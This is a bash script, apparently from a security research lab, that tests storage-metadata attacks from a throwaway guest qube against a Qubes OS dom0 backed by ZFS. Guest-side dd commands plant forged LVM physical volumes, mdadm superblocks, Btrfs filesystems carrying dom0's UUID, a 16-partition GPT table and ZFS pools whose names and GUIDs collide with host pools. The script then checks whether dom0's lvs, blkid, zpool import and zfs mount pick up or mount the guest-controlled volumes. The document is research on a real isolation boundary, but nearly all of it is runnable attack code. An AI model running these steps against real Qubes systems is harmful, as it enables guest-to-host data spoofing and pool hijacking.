#!/bin/bash
set -euo pipefail
echo "### 09-plant-hostile-payloads $(date -u +%FT%TZ) host=$(hostname) boot_id=$(cat /proc/sys/kernel/random/boot_id) kernel=$(uname -r) env=nested-lab-u49-on-e2e1 KSM=on-at-L0"
echo "WORKING: EXP-U49 - planting hostile zvol payloads from throwaway qube u49-att"
# Ensure payload blobs are staged inside u49-att:/tmp/u49-blobs
qvm-run -p -u root u49-att 'mkdir -p /tmp/u49-blobs' </dev/null
for f in pv-qubes_dom0.img pv-u25-guestvg.img md-u25.img btrfs-dom0-uuid.img btrfs-real-dom0-uuid.img zpool-other.img zpool-same-diffguid.img zpool-same-guid.img; do
  if [ -r "/root/exp-u49/blobs/$f" ]; then
    qvm-run -p -u root u49-att "test -s /tmp/u49-blobs/$f" </dev/null || qvm-run -p -u root u49-att "cat > /tmp/u49-blobs/$f" < "/root/exp-u49/blobs/$f"
  fi
done
qvm-run -p -u root u49-att 'ls -lh /tmp/u49-blobs/' </dev/null


# Stage guest-mk-gpt16.sh into u49-att
qvm-run -p -u root u49-att 'mkdir -p /tmp/u49-blobs && cat > /tmp/u49-blobs/guest-mk-gpt16.sh && chmod +x /tmp/u49-blobs/guest-mk-gpt16.sh' <<'GPTEOF'
#!/bin/bash
set -euo pipefail
DEV=${1:?block device}
PV_IMG=${2:-}
MD_IMG=${3:-}
BTRFS_IMG=${4:-}

swapoff -a 2>/dev/null || true
umount -l "${DEV}"* 2>/dev/null || true

dd if=/dev/zero of="$DEV" bs=1M count=2 conv=fsync status=none
{
  echo "label: gpt"
  for i in $(seq 1 16); do
    start=$(( 2048 + (i - 1) * 16384 ))
    echo "start=${start}, size=16384, name=u49part${i}"
  done
} | sfdisk --force "$DEV" >/dev/null
partprobe "$DEV" 2>/dev/null || true
sleep 1

if [ -n "$PV_IMG" ] && [ -r "$PV_IMG" ]; then
  dd if="$PV_IMG" of="${DEV}1" bs=1M count=2 conv=fsync status=none
  dd if="$PV_IMG" of="${DEV}10" bs=1M count=2 conv=fsync status=none
fi
if [ -n "$MD_IMG" ] && [ -r "$MD_IMG" ]; then
  dd if="$MD_IMG" of="${DEV}2" bs=1M count=2 conv=fsync status=none
  dd if="$MD_IMG" of="${DEV}11" bs=1M count=2 conv=fsync status=none
fi
if [ -n "$BTRFS_IMG" ] && [ -r "$BTRFS_IMG" ]; then
  dd if="$BTRFS_IMG" of="${DEV}3" bs=1M count=4 conv=fsync status=none
  dd if="$BTRFS_IMG" of="${DEV}12" bs=1M count=4 conv=fsync status=none
fi
for i in 4 5 6 7 8 9 13 14 15 16; do
  mkfs.ext4 -q -F -L "u49p${i}" "${DEV}${i}" 2>/dev/null || true
done
sync
blockdev --flushbufs "$DEV" 2>/dev/null || true
sfdisk -l "$DEV" | head -25

GPTEOF

# Helper inside u49-att to detach /dev/xvdb (/rw) and /dev/xvdc1 (swap) cleanly so guest can write raw bytes
qvm-run -p -u root u49-att '
set -e
swapoff /dev/xvdc1 2>/dev/null || true
systemctl stop qubes-mount-dirs.service 2>/dev/null || true
for m in /home /usr/local /rw/config /rw/usrlocal /rw; do
  umount -l "$m" 2>/dev/null || true
done
echo "Guest mounts detached; checking xvdb/xvdc:"
lsblk -o NAME,SIZE,TYPE,FSTYPE,MOUNTPOINT /dev/xvdb /dev/xvdc
'

echo "=================================================================="
echo "CASE 1: Plant LVM PV (VG qubes_dom0 on private xvdb, VG u25_guestvg on volatile xvdc1 & xvdc header)"
echo "=================================================================="
rm -f /run/blkid/blkid.tab
bash /root/exp-u49/bin/audit.sh c1_lvm arm
qvm-run -p -u root u49-att '
set -e
dd if=/dev/zero of=/dev/xvdb bs=1M count=4 conv=fsync status=none
dd if=/tmp/u49-blobs/pv-qubes_dom0.img of=/dev/xvdb bs=1M count=2 conv=fsync status=none
dd if=/tmp/u49-blobs/pv-u25-guestvg.img of=/dev/xvdc bs=1M count=2 conv=notrunc,fsync status=none
sync
blockdev --flushbufs /dev/xvdb 2>/dev/null || true
'
sleep 2
TAG=c1-lvm-running bash /root/exp-u49/bin/obs.sh
bash /root/exp-u49/bin/audit.sh c1_lvm report
echo "--- qubesd-style lvs query with use_devicesfile=0 (simulating Btrfs/ZFS-root dom0 without system.devices) ---"
lvs --noheadings -o vg_name,lv_name,lv_attr --config devices/use_devicesfile=0 2>&1 | head -n 25 || true

echo "=================================================================="
echo "CASE 2: Plant mdadm RAID superblock (private xvdb) & Btrfs with dom0 mounted UUID (volatile xvdc)"
echo "=================================================================="
DOM0_BTRFS_UUID=$(blkid -s UUID -o value /root/exp-u49/blobs/dom0-btrfs-host.img)
echo "Mounted dom0 Btrfs loop UUID=$DOM0_BTRFS_UUID -> findfs before: $(findfs UUID=$DOM0_BTRFS_UUID 2>&1)"
bash /root/exp-u49/bin/audit.sh c2_mdbtrfs arm
qvm-run -p -u root u49-att '
set -e
dd if=/dev/zero of=/dev/xvdb bs=1M count=8 conv=fsync status=none
dd if=/tmp/u49-blobs/md-u25.img of=/dev/xvdb bs=1M count=2 conv=fsync status=none
dd if=/tmp/u49-blobs/btrfs-real-dom0-uuid.img of=/dev/xvdc bs=1M count=128 conv=notrunc,fsync status=none
sync
'
sleep 2
TAG=c2-mdbtrfs-running bash /root/exp-u49/bin/obs.sh
echo "findfs UUID=$DOM0_BTRFS_UUID after guest write: $(findfs UUID=$DOM0_BTRFS_UUID 2>&1)"
echo "dom0 btrfs marker intact: $(cat /mnt/u49-dom0-btrfs/marker.txt)"
bash /root/exp-u49/bin/audit.sh c2_mdbtrfs report

echo "=================================================================="
echo "CASE 3: Plant 16-partition GPT table (LVM on p1/p10, md on p2/p11, Btrfs on p3/p12, ext4 on rest) on private xvdb"
echo "=================================================================="
bash /root/exp-u49/bin/audit.sh c3_gpt16 arm
qvm-run -p -u root u49-att '
/tmp/u49-blobs/guest-mk-gpt16.sh /dev/xvdb /tmp/u49-blobs/pv-qubes_dom0.img /tmp/u49-blobs/md-u25.img /tmp/u49-blobs/btrfs-real-dom0-uuid.img
'
sleep 2
echo "--- Try blockdev --rereadpt and partprobe on /dev/zd0 in dom0 under volmode=dev ---"
PRV_DEV=$(readlink -f /dev/zvol/zp/qubes/u49-att/private)
blockdev --rereadpt "$PRV_DEV" 2>&1 || echo "blockdev --rereadpt rc=$?"
partprobe "$PRV_DEV" 2>&1 || echo "partprobe rc=$?"
TAG=c3-gpt16-volmode-dev bash /root/exp-u49/bin/obs.sh
bash /root/exp-u49/bin/audit.sh c3_gpt16 report

echo "=================================================================="
echo "CASE 4: Plant ZFS pools from guest: u49guestpool on private xvdb, same-name 'zp' (diff GUID) on volatile xvdc"
echo "=================================================================="
rm -f /run/blkid/blkid.tab
bash /root/exp-u49/bin/audit.sh c4_zfs_plant arm
qvm-run -p -u root u49-att '
set -e
dd if=/dev/zero of=/dev/xvdb bs=1M count=8 conv=fsync status=none
dd if=/tmp/u49-blobs/zpool-other.img of=/dev/xvdb bs=1M count=128 conv=fsync status=none
dd if=/tmp/u49-blobs/zpool-same-diffguid.img of=/dev/xvdc bs=1M count=128 conv=notrunc,fsync status=none
sync
'
sleep 2
echo "--- 4a: Passive observation while running (NO zpool import run yet) ---"
TAG=c4a-zfs-passive-running bash /root/exp-u49/bin/obs.sh
bash /root/exp-u49/bin/audit.sh c4_zfs_plant report

echo "--- 4b: Admin runs 'zpool import' (read-only scan) while u49-att is running ---"
bash /root/exp-u49/bin/audit.sh c4_zpool_scan arm
zpool import 2>&1 || echo "zpool import rc=$?"
echo "--- blkid.tab after zpool import ---"
cat /run/blkid/blkid.tab 2>&1 || true
bash /root/exp-u49/bin/audit.sh c4_zpool_scan report

echo "--- 4c: Run zfs-import-scan.service + zfs-mount.service equivalent ('zpool import -aN -o cachefile=none' + 'zfs mount -a') ---"
rm -rf /tmp/u49-guest-mounted /tmp/u49-same-mounted
zpool import -aN -o cachefile=none 2>&1 || echo "zpool import -aN rc=$?"
zpool list -o name,guid,size,health,altroot,cachefile 2>&1
zfs list -o name,mountpoint,mounted 2>&1
zfs mount -a 2>&1 || echo "zfs mount -a rc=$?"
findmnt -t zfs 2>&1 || true
ls -la /tmp/u49-guest-mounted /tmp/u49-same-mounted 2>&1 || true
cat /tmp/u49-guest-mounted/marker.txt 2>&1 || true
# Cleanly export u49guestpool so dom0 stays clean for next cases
zpool export u49guestpool 2>&1 || true
rm -rf /tmp/u49-guest-mounted

echo "=================================================================="
echo "CASE 5: Same-name + SAME-GUID ZFS pool ('zp', guid=$(zpool list -H -o guid zp)) on private xvdb + second-pool collision test"
echo "=================================================================="
qvm-run -p -u root u49-att '
set -e
dd if=/tmp/u49-blobs/zpool-same-guid.img of=/dev/xvdb bs=1M count=128 conv=fsync status=none
sync
'
sleep 1
rm -f /run/blkid/blkid.tab
echo "--- 5a: 'zpool import' when private xvdb holds SAME name + SAME GUID as active dom0 pool zp, and volatile xvdc holds SAME name + DIFF GUID ---"
zpool import 2>&1 || echo "zpool import rc=$?"

echo "--- 5b: Second host zpool ('extpool') exported, then guest writes colliding 'extpool' into volatile xvdc ---"
truncate -s 128M /root/exp-u49/blobs/host-extpool.img
LE=$(losetup -f --show /root/exp-u49/blobs/host-extpool.img)
zpool create -f -o cachefile=none -m /tmp/u49-real-extpool extpool "$LE"
echo "REAL_HOST_EXTPOOL" > /tmp/u49-real-extpool/whose.txt
EXT_GUID=$(zpool list -H -o guid extpool)
zpool export extpool
echo "Host extpool exported on $LE (guid=$EXT_GUID)"

# Build a guest colliding pool named 'extpool' with higher txg inside u49-att (or stage blob and write from inside u49-att!)
truncate -s 128M /root/exp-u49/blobs/guest-extpool-sameguid.img
LG=$(losetup -f --show /root/exp-u49/blobs/guest-extpool-sameguid.img)
zpool create -f -o cachefile=none -R /tmp/u49-mkext gextp "$LG"
zfs create -o mountpoint=/tmp/u49-hijacked-extpool gextp/pwn
for k in 1 2 3 4 5; do echo "GUEST_SPOOFED_EXTPOOL_$k" > /tmp/u49-mkext/tmp/u49-hijacked-extpool/whose.txt; sync; done
GEXT_GUID=$(zpool list -H -o guid gextp)
zpool export gextp
losetup -d "$LG"
rmdir /tmp/u49-mkext/tmp/u49-hijacked-extpool /tmp/u49-mkext/tmp /tmp/u49-mkext 2>/dev/null || true
cp /root/exp-u49/blobs/guest-extpool-sameguid.img /root/exp-u49/blobs/guest-extpool-diffguid.img
python3 /root/exp-u49/bin/patch-zfs-label.py /root/exp-u49/blobs/guest-extpool-diffguid.img "$GEXT_GUID" "$GEXT_GUID" gextp extpool 2>&1 || true
# Note: 'gextp' is 5 bytes, 'extpool' is 7 bytes! Let's create with 7-byte name 'gextpoo' so patch-zfs-label.py matches byte length!
rm -f /root/exp-u49/blobs/guest-extpool-*.img
truncate -s 128M /root/exp-u49/blobs/guest-extpool-diffguid.img
LG=$(losetup -f --show /root/exp-u49/blobs/guest-extpool-diffguid.img)
zpool create -f -o cachefile=none -R /tmp/u49-mkext gextpoo "$LG"
zfs set mountpoint=/tmp/u49-real-extpool gextpoo
for k in 1 2 3 4 5 6; do echo "GUEST_SPOOFED_EXTPOOL_$k" > /tmp/u49-mkext/tmp/u49-real-extpool/whose.txt; sync; done
GEXT_GUID=$(zpool list -H -o guid gextpoo)
zpool export gextpoo
losetup -d "$LG"
rm -rf /tmp/u49-mkext
cp /root/exp-u49/blobs/guest-extpool-diffguid.img /root/exp-u49/blobs/guest-extpool-sameguid.img
python3 /root/exp-u49/bin/patch-zfs-label.py /root/exp-u49/blobs/guest-extpool-diffguid.img "$GEXT_GUID" "$GEXT_GUID" gextpoo extpool
python3 /root/exp-u49/bin/patch-zfs-label.py /root/exp-u49/blobs/guest-extpool-sameguid.img "$GEXT_GUID" "$EXT_GUID" gextpoo extpool

# Stage into u49-att and write from guest into volatile xvdc: first diff-guid 'extpool', test 'zpool import extpool'; then same-guid 'extpool', test 'zpool import' & 'zpool import extpool'
qvm-run -p -u root u49-att "cat > /tmp/u49-blobs/guest-extpool-diffguid.img" < /root/exp-u49/blobs/guest-extpool-diffguid.img
qvm-run -p -u root u49-att "cat > /tmp/u49-blobs/guest-extpool-sameguid.img" < /root/exp-u49/blobs/guest-extpool-sameguid.img

qvm-run -p -u root u49-att 'dd if=/tmp/u49-blobs/guest-extpool-diffguid.img of=/dev/xvdc bs=1M count=128 conv=notrunc,fsync status=none && sync'
rm -f /run/blkid/blkid.tab
echo "--- 5b-1: Both real host extpool ($LE) and guest zvol have pool name 'extpool' (DIFFERENT GUID): admin runs 'zpool import extpool' ---"
zpool import 2>&1 || true
zpool import -N extpool 2>&1 || echo "zpool import -N extpool (diff guid) rc=$?"
zpool list 2>&1

qvm-run -p -u root u49-att 'dd if=/tmp/u49-blobs/guest-extpool-sameguid.img of=/dev/xvdc bs=1M count=128 conv=notrunc,fsync status=none && sync'
rm -f /run/blkid/blkid.tab
echo "--- 5b-2: Guest zvol has pool name 'extpool' AND SAME POOL GUID ($EXT_GUID) with HIGHER TXG than real host extpool ($LE): admin runs 'zpool import extpool' ---"
zpool import 2>&1 || true
zpool import -N extpool 2>&1 || echo "zpool import -N extpool (same guid) rc=$?"
zpool status extpool 2>&1 || true
if zpool list extpool >/dev/null 2>&1; then
  zfs mount extpool 2>&1 || true
  echo "Mounted /tmp/u49-real-extpool/whose.txt contents:"
  cat /tmp/u49-real-extpool/whose.txt 2>&1 || true
  zpool export extpool 2>&1 || true
fi
losetup -d "$LE" 2>/dev/null || true
rm -rf /tmp/u49-real-extpool

echo "=================================================================="
echo "CASE 6: Shutdown observation — plant u49guestpool on private xvdb & pv-qubes_dom0 on volatile xvdc, then qvm-shutdown u49-att"
echo "=================================================================="
qvm-run -p -u root u49-att '
dd if=/tmp/u49-blobs/zpool-other.img of=/dev/xvdb bs=1M count=128 conv=fsync status=none
dd if=/tmp/u49-blobs/pv-qubes_dom0.img of=/dev/xvdc bs=1M count=2 conv=notrunc,fsync status=none
sync
'
rm -f /run/blkid/blkid.tab
bash /root/exp-u49/bin/audit.sh c6_shutdown arm
qvm-shutdown --wait --timeout 90 u49-att
sleep 2
TAG=c6-after-shutdown bash /root/exp-u49/bin/obs.sh
bash /root/exp-u49/bin/audit.sh c6_shutdown report
echo "--- zfs datasets after u49-att shutdown (note whether private & volatile zvols stay present in /dev/zd* while halted!) ---"
zfs list -t all -o name,type,volsize,volmode,org.qubes-os:part-of-qvm-pool zp
echo "--- zpool import while u49-att is HALTED ---"
zpool import 2>&1 || true
